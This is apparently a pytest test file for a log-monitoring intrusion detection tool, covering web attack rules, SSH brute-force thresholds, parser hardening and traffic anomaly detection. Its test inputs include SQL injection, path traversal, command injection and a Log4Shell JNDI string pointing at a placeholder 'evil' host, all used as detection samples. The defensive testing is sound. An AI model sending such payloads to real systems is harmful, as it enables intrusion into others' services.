import pytest
from conftest import access

from aegis.anomaly import TrafficMonitor
from aegis.config import AnomalyConfig
from aegis.detection import RuleEngine, load_rules
from aegis.parsers import clean_ip, parse_line

IP = "203.0.113.9"


def fire(lines, fmt="access", step=1.0):
    engine = RuleEngine(load_rules())
    found = []
    for i, line in enumerate(lines):
        event = parse_line(fmt, line, "test")
        if event:
            found += engine.process(event, 1000 + i * step)
    return [d.rule for d in found]


@pytest.mark.parametrize(
    ("target", "rule"),
    [
        ("/p?id=1%27%20UNION%20SELECT%20a%20FROM%20b", "web-sqli"),
        ("/p?id=1%2527%2520UNION%2520SELECT%2520a", "web-sqli"),  # double encoded
        ("/p?id=1/**/union/**/all/**/select/**/1", "web-sqli"),
        ("/p?id=1'+OR+'1'='1", "web-sqli"),
        ("/p?id=1+AND+sleep(5)", "web-sqli"),
        ("/f?n=../../../../etc/passwd", "web-path-traversal"),
        ("/f?n=%2e%2e%2f%2e%2e%2fsecret", "web-path-traversal"),
        ("/ping?h=1.1.1.1;cat%20/tmp/x", "web-command-injection"),
        ("/?x=${jndi:ldap://evil/a}", "web-log4shell-target"),
    ],
)
def test_web_attacks_are_detected(target, rule):
    assert rule in fire([access(IP, target)])


@pytest.mark.parametrize(
    "target",
    ["/", "/search?q=student+union+selection", "/blog/how-to-select-a-union-rep",
     "/shop?a=1&b=2;c=3", "/search?q=drop+off+table", "/orders?sort=and&page=2",
     "/docs/etc/passwords-guide", "/search?q=o'reilly+and+sons", "/s?q=cat;dog"],
)
def test_ordinary_requests_are_not(target):
    assert fire([access(IP, target)]) == []


def test_scanner_agent():
    assert fire([access(IP, "/", agent="sqlmap/1.8")]) == ["web-scanner"]


def test_threshold_needs_enough_hits_inside_the_window():
    line = f"Dec 25 10:00:00 h sshd[1]: Failed password for root from {IP} port 22 ssh2"
    assert fire([line] * 4, "sshd") == []
    assert fire([line] * 5, "sshd") == ["ssh-bruteforce"]
    assert fire([line] * 20, "sshd", step=60) == []


def test_enumeration_counts_distinct_paths():
    assert fire([access(IP, "/missing", 404)] * 100, step=0.1) == []
    assert "web-enumeration" in fire([access(IP, f"/m{i}", 404) for i in range(40)], step=0.1)


def test_login_after_bruteforce_is_correlated():
    fail = f"h sshd[1]: Failed password for root from {IP} port 22 ssh2"
    good = f"h sshd[1]: Accepted password for root from {IP} port 22 ssh2"
    other = "h sshd[1]: Accepted password for root from 203.0.113.10 port 22 ssh2"
    assert fire([good], "sshd") == []
    assert fire([fail] * 5 + [other, good], "sshd") == [
        "ssh-bruteforce", "ssh-login-after-bruteforce"
    ]


def test_username_cannot_forge_the_source_address():
    line = (f"h sshd[1]: Failed password for invalid user x from 198.51.100.1 port 1 ssh2 "
            f"from {IP} port 22 ssh2")
    assert parse_line("sshd", line, "t").ip == IP


def test_quotes_in_a_request_cannot_forge_fields():
    line = access(IP, r'/a\" 200 5 \"-\" \"x', 404)
    event = parse_line("access", line, "t")
    assert (event.ip, event.fields["status"]) == (IP, "404")


def test_broken_lines_are_ignored():
    for fmt in ("access", "sshd", "json"):
        for line in ("", "nonsense", "[1]", '{"ip": "x"', "\x00" * 50):
            parse_line(fmt, line, "t")
    assert parse_line("access", access("not-an-ip", "/"), "t") is None


def test_clean_ip():
    assert clean_ip("::ffff:203.0.113.9") == IP
    assert clean_ip("2001:DB8::1") == "2001:db8::1"
    assert clean_ip("1.2.3.4; drop") is None
    assert clean_ip("fe80::1%eth0") is None


def test_custom_rule_file(tmp_path):
    path = tmp_path / "r.yaml"
    path.write_text(
        "- {id: app-denied, title: Denied, severity: low, kind: json, match: {event: ^denied$}}\n"
        "- {id: web-sqli, title: Mine, severity: low, kind: web, match: {path: ^/x$}}\n"
    )
    rules = {r.id: r for r in load_rules([path], ["web-xss"])}
    assert rules["web-sqli"].title == "Mine" and "web-xss" not in rules
    event = parse_line("json", '{"event": "denied", "ip": "203.0.113.9"}', "app")
    assert [d.rule for d in RuleEngine(list(rules.values())).process(event, 0)] == ["app-denied"]


def test_bad_rules_are_rejected(tmp_path):
    path = tmp_path / "r.yaml"
    path.write_text("- {id: x, title: X, severity: low, kind: web, match: {path: '('}}")
    with pytest.raises(ValueError, match="invalid pattern"):
        load_rules([path])
    with pytest.raises(ValueError, match="unknown rules"):
        load_rules([], ["no-such-rule"])


def test_traffic_anomaly():
    monitor = TrafficMonitor(AnomalyConfig(warmup_buckets=10))
    now, results = 1000.0, []
    monitor.roll(now)
    for count in [100, 104, 97, 101, 99, 103, 98, 100, 102, 101, 110, 900, 100]:
        for i in range(count):
            monitor.record(IP if count == 900 else f"198.51.100.{i}", "200", False, now)
        now += 10
        results.append(monitor.roll(now)[1])
    assert [r is not None for r in results] == [False] * 11 + [True, False]
    assert results[11].top_ip == IP and results[11].top_share == 1
